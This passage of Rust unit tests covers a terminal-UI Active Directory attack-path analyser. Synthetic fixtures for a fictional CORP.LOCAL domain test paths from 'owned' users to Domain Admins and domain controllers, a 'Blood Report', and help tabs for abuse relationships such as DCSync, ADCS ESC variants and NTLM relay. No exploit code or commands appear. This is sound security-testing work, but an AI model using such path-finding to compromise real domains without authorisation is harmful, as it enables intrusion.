        dc.flags.set(NodeFlags::DOMAIN_CONTROLLER, true);
        let dc = builder.add_or_get_node(dc).unwrap();
        let mut admin_group = NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL");
        admin_group.sid = Some("S-1-5-21-1-512".to_owned());
        admin_group.object_id = admin_group.sid.clone();
        let admin_group = builder.add_or_get_node(admin_group).unwrap();
        let admin_user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ADMIN@CORP.LOCAL"))
            .unwrap();
        let mut other = NodeDraft::new(NodeKind::Group, "TIER0 SERVICE@CORP.LOCAL");
        other.flags.set(NodeFlags::HIGH_VALUE, true);
        let other = builder.add_or_get_node(other).unwrap();
        builder
            .add_edge(
                admin_user,
                admin_group,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();

        let starts = (1..=5)
            .map(|idx| {
                builder
                    .add_or_get_node(NodeDraft::new(
                        NodeKind::User,
                        format!("USER{idx}@CORP.LOCAL"),
                    ))
                    .unwrap()
            })
            .collect::<Vec<_>>();
        for target in [domain, dc, admin_group] {
            builder
                .add_edge(
                    starts[0],
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        for target in [dc, admin_user, admin_group, other] {
            builder
                .add_edge(
                    starts[1],
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        for target in [admin_user, admin_group, other] {
            builder
                .add_edge(
                    starts[2],
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        for target in [admin_group, other] {
            builder
                .add_edge(
                    starts[3],
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        builder
            .add_edge(
                starts[4],
                other,
                EdgeKind::GenericAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        let tiers = ui_tier_zero_target_priorities(&graph);
        let paths = ui_prioritized_tier_zero_paths(&graph, &starts, &tiers, 8, 25);
        let selected = paths
            .iter()
            .map(|path| (*path.nodes.first().unwrap(), *path.nodes.last().unwrap()))
            .collect::<Vec<_>>();

        assert_eq!(
            selected,
            vec![
                (starts[0], domain),
                (starts[1], dc),
                (starts[2], admin_user),
                (starts[3], admin_group),
                (starts[4], other),
            ]
        );
    }

    #[test]
    fn high_value_path_report_excludes_paths_starting_at_high_value_targets() {
        let mut builder = GraphBuilder::new();
        let mut high_value_source = NodeDraft::new(NodeKind::User, "HIGH-SOURCE@CORP.LOCAL");
        high_value_source.flags.set(NodeFlags::HIGH_VALUE, true);
        let high_value_source = builder.add_or_get_node(high_value_source).unwrap();
        let mut high_value_target = NodeDraft::new(NodeKind::Group, "HIGH-TARGET@CORP.LOCAL");
        high_value_target.flags.set(NodeFlags::HIGH_VALUE, true);
        let high_value_target = builder.add_or_get_node(high_value_target).unwrap();
        let ordinary_source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "USER@CORP.LOCAL"))
            .unwrap();
        for source in [high_value_source, ordinary_source] {
            builder
                .add_edge(
                    source,
                    high_value_target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let lines = blood_shortest_paths_to_high_value_lines(&graph);
        assert_eq!(lines.len(), 1);
        assert!(lines[0].contains("USER@CORP.LOCAL"));
        assert!(!lines[0].contains("HIGH-SOURCE@CORP.LOCAL"));
    }

    #[test]
    fn domain_controller_group_members_are_high_priority_path_targets() {
        let mut builder = GraphBuilder::new();
        let dc = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "DC01.CORP.LOCAL"))
            .unwrap();
        let mut dc_group = NodeDraft::new(NodeKind::Group, "DOMAIN CONTROLLERS@CORP.LOCAL");
        dc_group.sid = Some("S-1-5-21-1-516".to_owned());
        let dc_group = builder.add_or_get_node(dc_group).unwrap();
        let domain = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Domain, "CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                dc,
                dc_group,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        builder
            .add_edge(
                dc_group,
                domain,
                EdgeKind::GetChangesAll,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();

        assert!(ui_is_effective_domain_controller(&graph, dc));
        let tiers = ui_tier_zero_target_priorities(&graph);
        assert!(tiers.iter().flatten().any(|target| *target == dc));
        assert!(blood_shortest_paths_to_high_value_lines(&graph).is_empty());
    }

    #[test]
    fn shortest_path_searches_consider_every_start_even_when_one_is_owned() {
        let mut builder = GraphBuilder::new();
        let mut owned = NodeDraft::new(NodeKind::User, "OWNED@CORP.LOCAL");
        owned.flags.set(NodeFlags::OWNED, true);
        let owned = builder.add_or_get_node(owned).unwrap();
        let other = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "OTHER@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "TARGET@CORP.LOCAL"))
            .unwrap();
        for source in [owned, other] {
            builder
                .add_edge(
                    source,
                    target,
                    EdgeKind::GenericAll,
                    EdgeFlags::default(),
                    BTreeMap::new(),
                )
                .unwrap();
        }
        let graph = builder.finish().unwrap();

        let starts = ui_default_path_starts(&graph);
        assert_eq!(starts, vec![owned, other]);
        let paths = ui_shortest_paths_per_source(&graph, &starts, &[target], 8, 25);
        assert_eq!(
            paths
                .iter()
                .map(|path| *path.nodes.first().unwrap())
                .collect::<Vec<_>>(),
            vec![owned, other]
        );
    }

    #[test]
    fn ui_owned_path_starts_include_ui_marks() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.owned_nodes.insert(user);

        assert_eq!(graph.bitmap("owned").len(), 0);
        assert_eq!(ui_owned_path_starts(&graph, &state), vec![user]);
        assert_eq!(
            ui_node_ref(&graph, &state, user),
            "[User] ALICE@CORP.LOCAL [!!]"
        );
    }

    #[test]
    fn ou_structure_marks_owned_objects() {
        let mut builder = GraphBuilder::new();
        let mut ou = NodeDraft::new(NodeKind::OU, "IT@CORP.LOCAL");
        ou.distinguished_name = Some("OU=IT,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(ou).unwrap();
        let mut user = NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL");
        user.distinguished_name = Some("CN=ALICE,OU=IT,DC=CORP,DC=LOCAL".to_owned());
        let user = builder.add_or_get_node(user).unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.owned_nodes.insert(user);

        ui_map_ou_structure(&graph, &mut state);

        assert!(state
            .center_lines
            .join("\n")
            .contains("[User] ALICE@CORP.LOCAL [!!]"));
        assert!(!state.center_lines.iter().any(|line| {
            line.trim_start()
                .split_once(". ")
                .is_some_and(|(prefix, _)| prefix.parse::<usize>().is_ok())
        }));
        assert!(state
            .center_lines
            .iter()
            .any(|line| line.contains("[-] IT")));

        state.center_offset = 1;
        ui_toggle_ou(&graph, &mut state, "IT").unwrap();
        assert!(state
            .center_lines
            .iter()
            .any(|line| line.contains("[+] IT")));
        assert_eq!(state.center_offset, 1);

        state.hitboxes = vec![UiHitbox {
            x1: 1,
            x2: 1,
            y1: 1,
            y2: 1,
            label: "IT".to_owned(),
            action: UiClickAction::ToggleOu("ou=it,dc=corp,dc=local".to_owned()),
        }];
        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 1, 1).unwrap();
        assert!(state
            .center_lines
            .iter()
            .any(|line| line.contains("[-] IT")));
        assert_eq!(state.center_offset, 1);
    }

    #[test]
    fn directory_map_shows_allowed_containers_and_custom_ous_only() {
        let mut builder = GraphBuilder::new();
        let mut user = NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL");
        user.distinguished_name = Some("CN=ALICE,CN=USERS,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(user).unwrap();
        let mut computer = NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL");
        computer.distinguished_name = Some("CN=WS01,CN=COMPUTERS,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(computer).unwrap();
        let mut group = NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL");
        group.distinguished_name = Some("CN=HELPDESK,CN=USERS,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(group).unwrap();
        let mut child_user = NodeDraft::new(NodeKind::User, "BOB@CHILD.CORP.LOCAL");
        child_user.distinguished_name =
            Some("CN=BOB,CN=USERS,DC=CHILD,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(child_user).unwrap();
        let mut dc = NodeDraft::new(NodeKind::Computer, "DC01.CORP.LOCAL");
        dc.distinguished_name = Some("CN=DC01,OU=DOMAIN CONTROLLERS,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(dc).unwrap();
        let mut empty_ou = NodeDraft::new(NodeKind::OU, "EMPTY@CORP.LOCAL");
        empty_ou.distinguished_name = Some("OU=EMPTY,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(empty_ou).unwrap();
        let mut parent_ou = NodeDraft::new(NodeKind::OU, "ENGINEERING@CORP.LOCAL");
        parent_ou.distinguished_name = Some("OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(parent_ou).unwrap();
        let mut nested_ou = NodeDraft::new(NodeKind::OU, "SERVERS@CORP.LOCAL");
        nested_ou.distinguished_name =
            Some("OU=SERVERS,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(nested_ou).unwrap();
        let mut isolated_ou = NodeDraft::new(NodeKind::OU, "ISOLATED@CORP.LOCAL");
        isolated_ou.distinguished_name = Some("OU=ISOLATED,CN=SYSTEM,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(isolated_ou).unwrap();
        let mut gpo = NodeDraft::new(NodeKind::GPO, "DEFAULT DOMAIN POLICY@CORP.LOCAL");
        gpo.distinguished_name =
            Some("CN={GUID},CN=POLICIES,CN=SYSTEM,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(gpo).unwrap();
        let mut configuration = NodeDraft::new(NodeKind::Container, "CONFIGURATION@CORP.LOCAL");
        configuration.distinguished_name = Some("CN=CONFIGURATION,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(configuration).unwrap();
        let mut builtin_group = NodeDraft::new(NodeKind::Group, "ADMINISTRATORS@CORP.LOCAL");
        builtin_group.distinguished_name =
            Some("CN=ADMINISTRATORS,CN=BUILTIN,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(builtin_group).unwrap();
        let mut users_named_group = NodeDraft::new(NodeKind::Group, "USERS@CORP.LOCAL");
        users_named_group.distinguished_name =
            Some("CN=USERS,CN=BUILTIN,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(users_named_group).unwrap();
        let mut domain_controllers_named_group =
            NodeDraft::new(NodeKind::Group, "DOMAIN CONTROLLERS@CORP.LOCAL");
        domain_controllers_named_group.distinguished_name =
            Some("CN=DOMAIN CONTROLLERS,CN=USERS,DC=CORP,DC=LOCAL".to_owned());
        builder
            .add_or_get_node(domain_controllers_named_group)
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_map_ou_structure(&graph, &mut state);

        let tree = state.center_lines.join("\n");
        assert!(tree.contains("[-] CORP.LOCAL"));
        assert!(tree.contains("[-] CHILD.CORP.LOCAL"));
        assert!(tree.contains("[-] USERS"));
        assert!(tree.contains("[-] COMPUTERS"));
        assert!(tree.contains("[-] DOMAIN CONTROLLERS"));
        assert!(tree.contains("[-] EMPTY"));
        assert!(tree.contains("[-] ENGINEERING"));
        assert!(tree.contains("[-] SERVERS"));
        assert!(tree.contains("  [-] ISOLATED"));
        assert!(tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(tree.contains("[User] BOB@CHILD.CORP.LOCAL"));
        assert!(tree.contains("[Computer] WS01.CORP.LOCAL"));
        assert!(tree.contains("[Computer] DC01.CORP.LOCAL"));
        assert!(tree.contains("[Group] HELPDESK@CORP.LOCAL"));
        assert!(!tree.contains("BUILTIN"));
        assert!(!tree.contains("ADMINISTRATORS@CORP.LOCAL"));
        assert!(!tree.contains("CONFIGURATION"));
        assert!(!tree.contains("POLICIES"));
        assert!(!tree.contains("SYSTEM"));
        assert!(!tree.contains("DEFAULT DOMAIN POLICY"));
        assert!(!state
            .ou_rows
            .iter()
            .any(|row| row.dn == "cn=users,cn=builtin,dc=corp,dc=local"));
        assert!(!state
            .ou_rows
            .iter()
            .any(|row| { row.dn == "cn=domain controllers,cn=users,dc=corp,dc=local" }));
    }

    #[test]
    fn directory_map_filters_leaf_types_and_preserves_the_structure() {
        let mut builder = GraphBuilder::new();
        let mut engineering = NodeDraft::new(NodeKind::OU, "ENGINEERING@CORP.LOCAL");
        engineering.distinguished_name = Some("OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(engineering).unwrap();
        let mut empty = NodeDraft::new(NodeKind::OU, "EMPTY@CORP.LOCAL");
        empty.distinguished_name = Some("OU=EMPTY,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(empty).unwrap();
        let mut user = NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL");
        user.distinguished_name = Some("CN=ALICE,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(user).unwrap();
        let mut computer = NodeDraft::new(NodeKind::Computer, "WS01.CORP.LOCAL");
        computer.distinguished_name = Some("CN=WS01,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(computer).unwrap();
        let mut group = NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL");
        group.distinguished_name = Some("CN=HELPDESK,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(group).unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();

        ui_map_ou_structure(&graph, &mut state);

        assert_eq!(
            state.center_lines[0],
            "[V] Users  [V] Computers  [V] Groups  [V] Fold all"
        );
        let filter_spans = state.center_spans.get(&0).expect("filter spans");
        assert_eq!(filter_spans.len(), 4);
        assert!(ui_screen_style_spans(filter_spans, 1, 120)
            .iter()
            .all(|span| span.button));
        let filter_actions = filter_spans
            .iter()
            .map(|span| span.action.clone())
            .collect::<Vec<_>>();
        assert!(matches!(
            &filter_actions[0],
            UiClickAction::ToggleDirectoryObjectFilter(UiDirectoryObjectFilter::Users)
        ));
        assert!(matches!(
            &filter_actions[1],
            UiClickAction::ToggleDirectoryObjectFilter(UiDirectoryObjectFilter::Computers)
        ));
        assert!(matches!(
            &filter_actions[2],
            UiClickAction::ToggleDirectoryObjectFilter(UiDirectoryObjectFilter::Groups)
        ));
        assert!(matches!(
            &filter_actions[3],
            UiClickAction::ToggleAllDirectoryBranches
        ));
        let tree = state.center_lines.join("\n");
        assert!(tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(tree.contains("[Computer] WS01.CORP.LOCAL"));
        assert!(tree.contains("[Group] HELPDESK@CORP.LOCAL"));

        state.center_offset = 2;
        state.hitboxes = vec![UiHitbox {
            x1: 1,
            x2: 9,
            y1: 1,
            y2: 1,
            label: "Users".to_owned(),
            action: UiClickAction::ToggleDirectoryObjectFilter(UiDirectoryObjectFilter::Users),
        }];
        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 1, 1).unwrap();
        let tree = state.center_lines.join("\n");
        assert_eq!(
            state.center_lines[0],
            "[ ] Users  [V] Computers  [V] Groups  [V] Fold all"
        );
        assert!(!tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(tree.contains("[Computer] WS01.CORP.LOCAL"));
        assert!(tree.contains("[Group] HELPDESK@CORP.LOCAL"));
        assert_eq!(state.center_stats.users, 0);
        assert_eq!(state.center_stats.computers, 1);
        assert_eq!(state.center_stats.groups, 1);
        assert_eq!(state.center_offset, 2);

        for filter in [
            UiDirectoryObjectFilter::Computers,
            UiDirectoryObjectFilter::Groups,
        ] {
            state.toggle_directory_object_filter(filter);
            ui_map_ou_structure(&graph, &mut state);
        }
        let tree = state.center_lines.join("\n");
        assert!(!tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(!tree.contains("[Computer] WS01.CORP.LOCAL"));
        assert!(!tree.contains("[Group] HELPDESK@CORP.LOCAL"));
        assert!(tree.contains("[-] CORP.LOCAL"));
        assert!(tree.contains("[-] ENGINEERING"));
        assert!(tree.contains("[-] EMPTY"));

        state.toggle_directory_object_filter(UiDirectoryObjectFilter::Users);
        ui_map_ou_structure(&graph, &mut state);
        let tree = state.center_lines.join("\n");
        assert!(tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(!tree.contains("[Computer] WS01.CORP.LOCAL"));
        assert!(!tree.contains("[Group] HELPDESK@CORP.LOCAL"));
    }

    #[test]
    fn directory_map_fold_unfold_all_preserves_filters_and_scroll_offset() {
        let mut builder = GraphBuilder::new();
        for (name, dn) in [
            ("ENGINEERING@CORP.LOCAL", "OU=ENGINEERING,DC=CORP,DC=LOCAL"),
            (
                "SERVERS@CORP.LOCAL",
                "OU=SERVERS,OU=ENGINEERING,DC=CORP,DC=LOCAL",
            ),
            (
                "WEB@CORP.LOCAL",
                "OU=WEB,OU=SERVERS,OU=ENGINEERING,DC=CORP,DC=LOCAL",
            ),
        ] {
            let mut ou = NodeDraft::new(NodeKind::OU, name);
            ou.distinguished_name = Some(dn.to_owned());
            builder.add_or_get_node(ou).unwrap();
        }
        let mut user = NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL");
        user.distinguished_name =
            Some("CN=ALICE,OU=WEB,OU=SERVERS,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(user).unwrap();
        let mut group = NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL");
        group.distinguished_name = Some("CN=HELPDESK,OU=ENGINEERING,DC=CORP,DC=LOCAL".to_owned());
        builder.add_or_get_node(group).unwrap();
        let mut graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.directory_groups_visible = false;

        ui_map_ou_structure(&graph, &mut state);

        assert_eq!(
            state.center_lines[0],
            "[V] Users  [V] Computers  [ ] Groups  [ ] Unfold all"
        );
        assert!(state
            .center_lines
            .iter()
            .any(|line| line.contains("[+] WEB")));
        assert!(!state
            .center_lines
            .iter()
            .any(|line| line.contains("ALICE@CORP.LOCAL")));

        state.center_offset = 2;
        state.hitboxes = vec![UiHitbox {
            x1: 1,
            x2: 16,
            y1: 1,
            y2: 1,
            label: "Unfold all".to_owned(),
            action: UiClickAction::ToggleAllDirectoryBranches,
        }];
        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 1, 1).unwrap();
        let tree = state.center_lines.join("\n");
        assert_eq!(
            state.center_lines[0],
            "[V] Users  [V] Computers  [ ] Groups  [V] Fold all"
        );
        assert!(tree.contains("[-] WEB"));
        assert!(tree.contains("[User] ALICE@CORP.LOCAL"));
        assert!(!tree.contains("[Group] HELPDESK@CORP.LOCAL"));
        assert_eq!(state.center_offset, 2);

        state.hitboxes = vec![UiHitbox {
            x1: 1,
            x2: 14,
            y1: 1,
            y2: 1,
            label: "Fold all".to_owned(),
            action: UiClickAction::ToggleAllDirectoryBranches,
        }];
        handle_ui_click(&mut graph, &PathBuf::from("unused-cache"), &mut state, 1, 1).unwrap();
        let tree = state.center_lines.join("\n");
        assert_eq!(
            state.center_lines[0],
            "[V] Users  [V] Computers  [ ] Groups  [ ] Unfold all"
        );
        assert!(tree.contains("[+] CORP.LOCAL"));
        assert!(!tree.contains("[Group] HELPDESK@CORP.LOCAL"));
        assert_eq!(state.center_offset, 2);
    }

    #[test]
    fn blood_report_marks_ui_owned_users() {
        let mut builder = GraphBuilder::new();
        let mut admins = NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL");
        admins.sid = Some("S-1-5-21-1-512".to_owned());
        let admins = builder.add_or_get_node(admins).unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ROOT.USER@CORP.LOCAL"))
            .unwrap();
        builder
            .add_edge(
                user,
                admins,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let owned = BTreeSet::from([user]);

        let report = blood_report_with_owned(&graph, Some(&owned)).unwrap();

        assert!(report.contains("ROOT.USER@CORP.LOCAL [!!]"));
    }

    #[test]
    fn blood_report_entities_are_clickable() {
        let mut builder = GraphBuilder::new();
        let mut admins = NodeDraft::new(NodeKind::Group, "DOMAIN ADMINS@CORP.LOCAL");
        admins.sid = Some("S-1-5-21-1-512".to_owned());
        let admins = builder.add_or_get_node(admins).unwrap();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ROOT.USER@CORP.LOCAL"))
            .unwrap();
        let membership = builder
            .add_edge(
                user,
                admins,
                EdgeKind::MemberOf,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let report = blood_report_with_owned(&graph, Some(&BTreeSet::from([user]))).unwrap();
        let mut state = UiState::new();

        ui_set_blood_report(&graph, &mut state, &report);

        let clickable_ids = state
            .center_spans
            .values()
            .flatten()
            .filter_map(|span| match &span.action {
                UiClickAction::SelectNode(id) => Some(*id),
                _ => None,
            })
            .collect::<BTreeSet<_>>();
        assert!(clickable_ids.contains(&admins));
        assert!(clickable_ids.contains(&user));
        assert!(!state
            .center_spans
            .values()
            .flatten()
            .any(|span| matches!(span.action, UiClickAction::SelectEdge(id) if id == membership)));
        assert_eq!(state.center_title, "Blood Report");
    }

    #[test]
    fn blood_report_relationship_without_description_still_opens_edge_info() {
        let mut builder = GraphBuilder::new();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "LOCAL ADMINS"))
            .unwrap();
        let computer = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Computer, "SERVER01.CORP.LOCAL"))
            .unwrap();
        let edge = builder
            .add_edge(
                group,
                computer,
                EdgeKind::LocalToComputer,
                EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let report = "[+] ACL : LOCAL ADMINS--> LocalToComputer --> SERVER01.CORP.LOCAL";
        let mut state = UiState::new();

        ui_set_blood_report(&graph, &mut state, report);

        assert!(state
            .center_spans
            .values()
            .flatten()
            .any(|span| { matches!(span.action, UiClickAction::SelectEdge(id) if id == edge) }));
        state.selected_edge = Some(edge);
        let right = ui_right_panel(&graph, &state).join("\n");
        assert!(right.contains("Relation: LocalToComputer"));
        assert!(right.contains("Source: [Group] LOCAL ADMINS"));
        assert!(right.contains("Target: [Computer] SERVER01.CORP.LOCAL"));
    }

    #[test]
    fn owned_marker_colors_only_exclamation_marks_red() {
        let colored = ui_colorize_tokens("ALICE@CORP.LOCAL [!!]");

        assert!(colored.contains(&format!("{}[", ui_ansi_fg(UI_COLOR_MUTED))));
        assert!(colored.contains(&format!("{}!!", ui_ansi_fg(UI_COLOR_ERROR))));
        assert!(colored.contains(&format!("{}]", ui_ansi_fg(UI_COLOR_MUTED))));
        assert!(!colored.contains(&format!("{}[!!]", ui_ansi_fg(UI_COLOR_ERROR))));
    }

    #[test]
    fn descriptive_help_line_with_errors_is_not_a_warning() {
        assert!(!ui_is_warning_line(
            "Center column Results, paths, reports, errors, and this help."
        ));
        assert!(ui_is_warning_line("Failed to load graph data"));
    }

    #[test]
    fn ui_undo_restores_only_the_last_window_state() {
        let mut state = UiState::new();
        state.center_title = "First view".to_owned();
        state.center_lines = vec!["first".to_owned()];
        state.remember_window();

        state.center_title = "Second view".to_owned();
        state.center_lines = vec!["second".to_owned()];
        state.remember_window();

        state.center_title = "Third view".to_owned();
        state.center_lines = vec!["third".to_owned()];

        assert!(state.restore_previous_window());
        assert_eq!(state.center_title, "Second view");
        assert_eq!(state.center_lines, ["second"]);
        assert!(!state.restore_previous_window());
    }

    #[test]
    fn right_panel_formats_all_datetime_property_patterns() {
        let timestamp = PropertyValue::U64(1_677_058_908);
        for key in [
            "badpasswordtime",
            "lockouttime",
            "lastlogoff",
            "created_at",
            "certificateNotAfter",
            "customTimestamp",
        ] {
            assert_eq!(
                ui_human_datetime_value(key, &timestamp, "1677058908").as_deref(),
                Some("2023-02-22 09:41:48 UTC"),
                "property {key} was not formatted as a datetime"
            );
        }
    }

    #[test]
    fn right_panel_does_not_format_durations_as_datetimes() {
        for key in ["lockoutduration", "ticketlifetime", "serviceuptime"] {
            assert!(!ui_is_datetime_property_key(key));
        }
        assert_eq!(
            ui_human_datetime_value(
                "accountExpires",
                &PropertyValue::U64(i64::MAX as u64),
                &i64::MAX.to_string(),
            )
            .as_deref(),
            Some("never")
        );
    }

    #[test]
    fn right_panel_shows_user_and_group_relationship_buttons() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let group = builder
            .add_or_get_node(NodeDraft::new(NodeKind::Group, "HELPDESK@CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();

        state.selected = Some(user);
        let user_panel = ui_right_panel(&graph, &state).join("\n");
        assert!(user_panel.contains("[🔗SHOW EDGES]"));
        assert!(user_panel.contains("[👥MEMBER OF]"));
        assert!(user_panel.contains("[💻SESSIONS]"));
        assert!(!user_panel.contains("[👥MEMBERS]"));

        state.selected = Some(group);
        let group_panel = ui_right_panel(&graph, &state).join("\n");
        assert!(group_panel.contains("[🔗SHOW EDGES]"));
        assert!(group_panel.contains("[👥MEMBERS]"));
        assert!(!group_panel.contains("[👥MEMBER OF]"));
        assert!(!group_panel.contains("[💻SESSIONS]"));
    }

    #[test]
    fn primary_buttons_use_requested_uppercase_labels() {
        let mut builder = GraphBuilder::new();
        let user = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let graph = builder.finish().unwrap();
        let mut state = UiState::new();
        state.selected = Some(user);
        state.owned_nodes.insert(user);

        let left = ui_left_panel(&graph, &state, 40)
            .into_iter()
            .map(|line| line.text)
            .collect::<Vec<_>>();
        assert!(left.iter().any(|line| line == "[🩸BLOOD🩸]"));
        assert!(left.iter().any(|line| line == "[▶RUN PATH FIND]"));
        assert!(ui_query_line(&state, 120).contains("[▶RUN QUERY]"));

        let right = ui_right_panel(&graph, &state);
        assert!(right.iter().any(|line| line == "[💀OWNED💀] marked"));

        assert_eq!(ui_display_width("[🩸BLOOD🩸]"), 11);
        assert_eq!(ui_display_width("[💀OWNED💀]"), 11);
        assert_eq!(ui_display_width("[🐧LINUX ABUSE]"), 15);
        assert_eq!(ui_display_width("[🪟WINDOWS ABUSE]"), 17);
        assert_eq!(ui_display_width(&ui_pad("[🩸BLOOD🩸]", 20)), 20);
    }

    #[test]
    fn relationships_with_help_have_clickable_relation_spans() {
        let mut builder = GraphBuilder::new();
        let source = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "ALICE@CORP.LOCAL"))
            .unwrap();
        let target = builder
            .add_or_get_node(NodeDraft::new(NodeKind::User, "BOB@CORP.LOCAL"))
            .unwrap();
        let write_dacl = builder
            .add_edge(
                source,
                target,
                EdgeKind::WriteDacl,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let generic_all = builder
            .add_edge(
                source,
                target,
                EdgeKind::GenericAll,
                abh_schema::EdgeFlags::default(),
                BTreeMap::new(),
            )
            .unwrap();
        let graph = builder.finish().unwrap();
        let state = UiState::new();

        let write_dacl_row = ui_edge_lines(&graph, &state, &[write_dacl]).remove(0);
        assert!(write_dacl_row.spans.iter().any(|span| {
            matches!(span.action, UiClickAction::SelectEdge(id) if id == write_dacl)
        }));

        let generic_all_row = ui_edge_lines(&graph, &state, &[generic_all]).remove(0);
        assert!(generic_all_row.spans.iter().any(|span| {
            matches!(span.action, UiClickAction::SelectEdge(id) if id == generic_all)
        }));
    }

    #[test]
    fn every_requested_relationship_renders_all_five_help_tabs() {
        let additions = [
            "ADCSESC1",
            "ADCSESC10a",
            "ADCSESC10b",
            "ADCSESC13",
            "ADCSESC3",
            "ADCSESC4",
            "ADCSESC6a",
            "ADCSESC6b",
            "ADCSESC9a",
            "ADCSESC9b",
            "AbuseTGTDelegation",
            "AddAllowedToAct",
            "AddKeyCredentialLink",
            "AddMember",
            "AddSelf",
            "AdminTo",
            "AllExtendedRights",
            "AllowedToAct",
            "AllowedToDelegate",
            "CanPSRemote",
            "CanRDP",
            "ClaimSpecialIdentity",
            "CoerceAndRelayNTLMToADCS",
            "CoerceAndRelayNTLMToLDAP",
            "CoerceAndRelayNTLMToLDAPS",
            "CoerceAndRelayNTLMToSMB",
            "CoerceToTGT",
            "Contains",
            "CrossForestTrust",
            "DCFor",
            "DCSync",
            "MemberOfLocalGroup",
        ];
        assert_eq!(GENERATED_HELP_RELATIONSHIPS.len(), 81);
        for relationship in additions {
            assert!(GENERATED_HELP_RELATIONSHIPS.contains(&relationship));
        }
        for relationship in GENERATED_HELP_RELATIONSHIPS {
            assert!(ui_relationship_has_help(relationship));
